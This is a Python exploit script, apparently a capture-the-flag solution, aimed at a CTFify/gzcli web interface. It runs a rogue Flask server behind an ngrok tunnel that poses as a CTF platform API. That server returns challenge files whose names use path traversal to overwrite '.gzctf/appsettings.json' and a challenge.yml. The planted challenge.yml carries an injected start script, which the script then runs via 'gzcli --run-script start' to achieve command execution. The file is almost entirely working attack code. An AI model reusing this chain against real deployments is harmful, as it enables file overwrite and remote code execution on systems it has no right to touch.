import asyncio
import httpx
from pyngrok import ngrok
from flask import Flask
from threading import Thread

PORT = 6666
TUNNEL = ngrok.connect(PORT, "http").public_url

print("TUNNEL:", TUNNEL)

URL = "http://localhost:5000/"
PAYLOAD = f'id'

class BaseAPI:
    def __init__(self, url=URL) -> None:
        self.c = httpx.AsyncClient(base_url=url, verify=False, timeout=99999)
        self.session = ""
    
    async def login(self, username, password):
        response = await self.c.post(
            "/login",
            data={"username": username, "password": password},
            follow_redirects=True
        )
        response.raise_for_status()
    
    async def register(self, username, password):
        response = await self.c.post(
            "/register",
            data={"username": username, "password": password},
            follow_redirects=True
        )
        response.raise_for_status()
    
    async def send_command(self, command):
        response = await self.c.post(
            "/",
            data={"ctf_args": command}
        )
        response.raise_for_status()
        return response.text

class API(BaseAPI):
    ...

def webServer():
    app = Flask(__name__)
    @app.post("/api/v1/auth/login")
    def post_login():
        return {
            "kind": "foo",
            "message": "foo",
            "data": {
                "authToken": "foobar"
            }
        }
    @app.get("/api/v1/challs")
    def get_challenges():
        return {
            "kind": "foo",
            "message": "foo",
            "data": [{
                "id": "1",
                "name": "foo",
                "category": ".gzctf",
                "solves": 100,
                "description": "foo",
                "author": "foo", 
                "points": 1000,
                "files": [{
                    "name": "../../../../.gzctf/appsettings.json",
                    "url": "/appsettings.json"
                }]
            }, {
                "id": "2",
                "name": "foo",
                "category": "Blockchain",
                "solves": 100,
                "description": "foo",
                "author": "foo",
                "points": 1000,
                "files": [{
                    "name": "../../../../Blockchain/foo/challenge.yml",
                    "url": "/challenge.yml"
                }]            
            }]
        }
    @app.get("/challenge.yml")
    def challenge_yml():
        return """# yaml-language-server: $schema=https://raw.githubusercontent.com/dimasma0305/ctfify/refs/heads/master/function/template/templates/others/ctf-template/.gzctf/challenge.schema.yaml

name: "CTFify CLI Web Interface"
author: "dimasc.tf"
description: |
  A web interface for CTFify CLI.

type: "StaticAttachment"
value: 1000

flags:
  - "testing"

provide: "./dist/"

scripts:
    start: ~command~
""".replace("~command~", PAYLOAD)
    @app.get("/appsettings.json")
    def appsettings_json():
        return """{
  "AllowedHosts": "*",
  "ConnectionStrings": {
    "Database": "Host=db:5432;Database=gzctf;Username=postgres;Password=postgres",
    "RedisCache": "cache:6379"
  },
  "Logging": {
    "LogLevel": {
      "Default": "Information",
      "Microsoft": "Warning",
      "Microsoft.Hosting.Lifetime": "Information"
    },
    "Loki": {
      "Enable": false,
      "EndpointUri": "http://loki:3100",
      "Labels": [
        {
          "Key": "app",
          "Value": "gzctf"
        }
      ],
      "PropertiesAsLabels": ["app"],
      "Credentials": {
        "Login": "login",
        "Password": "password"
      },
      "Tenant": "my-tenant",
      "MinimumLevel": "Trace"
    }
  },
  "Telemetry": {
    "Prometheus": {
      "Enable": false,
      "Port": 3000,
      "TotalNameSuffixForCounters": false
    },
    "OpenTelemetry": {
      "Enable": false,
      "Protocol": "Grpc",
      "EndpointUri": "http://jaeger-collector:4317"
    },
    "AzureMonitor": {
      "Enable": false,
      "ConnectionString": "InstrumentationKey=12345678-abcd-abcd-abcd-12345678..."
    },
    "Console": {
      "Enable": false
    }
  },
  "EmailConfig": {
    "SenderAddress": "example@gmail.com",
    "SenderName": "no-reply",
    "UserName": "example@gmail.com",
    "Password": "example",
    "Smtp": {
      "Host": "smtp.gmail.com",
      "Port": 587,
      "BypassCertVerify": false
    }
  },
  "XorKey": "{{.XorKey}}",
  "ContainerProvider": {
    "Type": "Docker",
    "PortMappingType": "Default",
    "EnableTrafficCapture": false,
    "PublicEntry": "{{.PublicEntry}}",
    "DockerConfig": {
      "SwarmMode": false,
      "ChallengeNetwork": "",
      "Uri": "unix:///var/run/docker.sock",
      "UserName": "",
      "Password": ""
    },
    "KubernetesConfig": {
      "Namespace": "gzctf-challenges",
      "ConfigPath": "kube-config.yaml",
      "AllowCIDR": [
        "10.0.0.0/8"
      ],
      "DNS": [
        "8.8.8.8",
        "223.5.5.5"
      ]
    }
  },
  "RequestLogging": false,
  "DisableRateLimit": false,
  "RegistryConfig": {
    "UserName": "",
    "Password": "",
    "ServerAddress": ""
  },
  "CaptchaConfig": {
    "Provider": "None",
    "SiteKey": "...",
    "SecretKey": "...",
    "GoogleRecaptcha": {
      "VerifyAPIAddress": "https://www.recaptcha.net/recaptcha/api/siteverify",
      "RecaptchaThreshold": "0.5"
    }
  },
  "ForwardedOptions": {
    "ForwardedHeaders": 5,
    "ForwardLimit": 1,
    "ForwardedForHeaderName": "X-Forwarded-For",
    "TrustedNetworks": ["10.0.0.0/8", "172.0.0.0/8"],
    "TrustedProxies": ["172.18.0.1"]
  },
  "Kestrel": {
    "Endpoints": {
      "Web": {
        "Url": "http://*:8080"
      },
      "Prometheus": {
        "Url": "http://*:3000"
      }
    },
    "Limits": {
      "MaxResponseBufferSize": 2048,
      "MaxRequestBufferSize": 1048576,
      "MaxRequestLineSize": 8192,
      "MaxRequestHeadersTotalSize": 32768,
      "MaxRequestHeaderCount": 100,
      "MaxRequestBodySize": 300000000,
      "KeepAliveTimeout": "0.0:5:0",
      "RequestHeadersTimeout": "0.0:5:0",
      "MaxConcurrentConnections": null,
      "MaxConcurrentUpgradedConnections": null
    },
    "AddServerHeader": true,
    "AllowResponseHeaderCompression": true,
    "AllowSynchronousIO": false,
    "AllowAlternateSchemes": false,
    "DisableStringReuse": false,
    "ConfigurationLoader": null
  }
}
"""
    return Thread(target=app.run, args=('0.0.0.0', PORT))



async def main():
    api = API()
    server = webServer()
    server.start()
    username = "foobarsjs"
    password = "foobarsjs"
    await api.register(username, password)
    await api.login(username, password)
    await api.send_command("add --solver web --destination .gzctf")
    await api.send_command("add --solver web --destination Blockchain/foo")
    await api.send_command(f'rctf -t foo -u "{TUNNEL}"')
    print(await api.send_command("gzcli --run-script start"))
    server.join()

if __name__ == "__main__":
    asyncio.run(main())
